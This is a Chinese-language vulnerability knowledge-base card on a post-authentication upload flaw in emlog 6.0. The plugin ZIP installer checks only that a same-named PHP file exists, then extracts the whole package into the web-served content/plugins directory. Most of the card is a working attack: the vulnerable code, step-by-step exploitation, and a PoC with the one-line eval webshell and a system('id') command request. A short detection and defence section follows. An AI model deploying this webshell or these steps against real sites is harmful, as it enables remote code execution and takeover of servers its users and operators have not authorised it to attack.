---
id: web-generic-file-upload-emlog-admin-plugin-zip-same-name-php-webshell
title: emlog 6.0 后台插件 ZIP 上传：emUnZip 只校验「同名文件夹+同名 PHP」存在即全量解压，content/plugins 落 PHP Webshell
type: scenario
domain: web
path: web/generic/file-upload
technique: emlog-plugin-zip-emunzip-same-name-php-extract
tags:
- php
- emlog
- cms
- file-upload
- zip
- plugin-install
- webshell
- post-auth
cve: []
severity: high
confidence: high
affected_versions: emlog 6.0
status: verified
created: '2026-11-22'
updated: '2026-12-09'
verification:
  verified_by: verifier-V1010
  verified_at: '2026-12-09T21:54:06+08:00'
  notes: 已对照原文与图11-13核对：admin/plugin.php upload_zip 只校验 zip 后缀，emUnZip plugin 分支取首个条目顶级目录名并仅验证同名 PHP 存在，随后整包 extractTo ../content/plugins/；图12 证实 shell.zip 内 shell/shell.php 31 字节，图13 证实落地 emlog6.0/content/plugins/shell/shell.php 且内容为 @eval($_POST[a]) 一句话。dedup_review 成立：既有模板卡为 EMLOG Pro 2.5.4 tpl 分支 header.php→content/templates，本卡为 emlog 6.0 plugin 分支同名 PHP→content/plugins，端点/校验分支/包结构/落地目录均不同，按不同触发条件独立保留。模板上传场景与既有卡同链，worker 跳过合理。
url: /docs/web/generic/file-upload/web-generic-file-upload-emlog-admin-plugin-zip-same-name-php-webshell/
draft: false
kb_aliases:
- emlog 插件上传 getshell
- emUnZip plugin 分支
- content/plugins 写马
- emlog 6.0 文件上传
- 插件安装 ZIP 解压
---

## 一句话结论

emlog 6.0 后台插件上传（`/admin/plugin.php` 的 `action=upload_zip`）把 ZIP 交给 `emUnZip($zipfile['tmp_name'], '../content/plugins/', 'plugin')`；`plugin` 分支只取出 ZIP 第一个条目推出的顶级目录名 `$plugin_name`，校验 `$dir.$plugin_name.'.php'` 存在（如 `shell/shell.php`），随后把 **整个 ZIP** 解压到 Web 根下的 `content/plugins/`，压缩包里的 PHP 直接落地执行。

## 原理

- 入口（`admin/plugin.php`）：
  ```php
  if ($action == 'upload_zip') {
      LoginAuth::checkToken();
      $zipfile = isset($_FILES['pluzip']) ? $_FILES['pluzip'] : '';
      if (!$zipfile || $zipfile['error'] >= 1 || empty($zipfile['tmp_name'])) { emMsg('插件上传失败'); }
      if (getFileSuffix($zipfile['name']) != 'zip') { emDirect("./plugin.php?error_f=1"); }
      $ret = emUnZip($zipfile['tmp_name'], '../content/plugins/', 'plugin');
      ...
  }
  ```
  外层只校验上传文件后缀为 `zip`，解压逻辑全部交给 `emUnZip`。
- 校验逻辑（`include/lib/common.php` 的 `emUnZip`）：
  ```php
  $r = explode('/', $zip->getNameIndex(0), 2);
  $dir = isset($r[0]) ? $r[0] . '/' : '';   // ZIP 第一个条目推断顶级目录
  case 'plugin':
      $plugin_name = substr($dir, 0, -1);
      $re = $zip->getFromName($dir . $plugin_name . '.php');
      if (false === $re) return -1;         // 仅校验「同名 PHP 存在」
      break;
  ...
  if (true === @$zip->extractTo($path)) { $zip->close(); return 0; }
  ```
  `$plugin_name` 是解压后文件夹名，`$dir` 在其后加 `/`；只要包内存在 `<目录>/<目录名>.php` 就放行。校验只看文件是否存在，不检查 **后缀组合、内容、ZIP 内其他条目路径**，然后 `extractTo('../content/plugins/')` 把全部条目解压。
- 为什么能执行：`content/plugins/` 位于站点 Web 根下（原文工程结构 `emlog6.0/content/plugins/shell/shell.php`），Web 服务器按 `.php` 后缀交给 PHP 解析，访问 `/content/plugins/shell/shell.php` 即执行。
- 危害：持有后台会话即可从「正常插件安装功能」直接获得 WebShell，无需绕过后台上传限制；也可借插件目录落任意 PHP/文件，进一步横向。

## 触发条件

- 目标为 emlog 6.0（原文审计版本）。
- 攻击者持有有效后台会话（插件上传为后台功能），并带页面 CSRF token（`LoginAuth::checkToken()`）。
- `content/plugins/` 目录对 Web 进程可写，且该目录下 `.php` 被 Web 服务器解析（默认部署即如此）。
- ZIP 第一个条目能推出顶级目录，且该目录下存在与目录同名的 `.php` 文件（如 `shell/` + `shell/shell.php`）。

## 利用步骤

1. 本地构造插件包：
   ```text
   shell.zip
   └── shell/
       └── shell.php    # <?php @eval($_POST['a']); ?>
   ```
   确保 `shell/shell.php` 位于顶级目录 `shell/` 下，满足 `getFromName('shell/shell.php')` 存在性校验。
2. 将 `shell/` 压缩为 `shell.zip`（第一个条目为 `shell/` 或 `shell/shell.php`，使 `getNameIndex(0)` 推出的 `$dir` 为 `shell/`）。
3. 登录后台进入「插件 → 安装插件」，上传 `shell.zip`；`emUnZip` 校验通过后返回 0，解压完成后落盘。
4. 访问 `http://target/content/plugins/shell/shell.php`，POST `a=phpinfo();` 或 `a=system('id');` 验证命令执行。
5. 将探针替换为完整 Webshell/内存马等，按需继续利用。

## PoC

```text
shell.zip
└── shell/
    └── shell.php
```

`shell.php`（原文 webshell，31 字节）：

```php
<?php @eval($_POST['a']); ?>
```

探测变体：

```php
<?php phpinfo(); ?>
```

访问：

```text
POST /content/plugins/shell/shell.php
a=system('id');
```

失败分支：若 ZIP 内没有 `<顶级目录>/<顶级目录名>.php`，`emUnZip` 返回 -1，页面跳转 `error_e=1`，即校验未通过。

## 变体与关联

- 变体：顶级目录名可任意（`shell/`、`hack/`、随机名），每次换名可避免覆盖；目录内 PHP 可放 phpinfo、命令马、加密马；ZIP 内其他文件会一并解压，可夹带 `.htaccess` 等。
- 关联：[[web-generic-file-upload-emlog-template-zip-header-php-rce]]（同产品模板上传走同一 `emUnZip` 的 `tpl` 分支，仅校验 `header.php` 存在；本卡是插件分支，校验要求与落地目录不同）；[[web-generic-sqli-emlog-admin-tag-delete-numeric-array-key]]、[[web-generic-sqli-emlog-admin-widgets-option-value-serialize-breakout]]（同文章后台注入）。
- 边界：原文未利用 ZIP 条目路径穿越（Zip Slip），`extractTo` 是否受 `../` 条目影响需另行验证；若 `emUnZip` 后续版本增加条目扩展名/路径白名单或 `content/` 禁止 PHP 执行，则失效。

## 检测与防御

- 检测：后台插件上传请求携带 ZIP，包内出现与目录同名的 `.php` 且内容含 `<?php`、`eval`、`system` 等特征；`content/plugins/` 下新增目录与 PHP 文件。
- 检测：访问 `/content/plugins/*/*.php` 的请求，尤其是刚创建的目录；Web 日志中该路径返回 200。
- 防御：插件 ZIP 安装时按白名单校验每个条目的扩展名与路径（拒绝 `php`、`phtml`、`.htaccess` 等），校验文件内容/签名而非存在性；安装前二次确认或收紧插件安装权限。
- 防御：将插件目录配置为禁止脚本执行（Nginx/Apache 层），或解压到 Web 根之外再按需加载；及时更新 emlog 版本，后台强口令与操作审计。
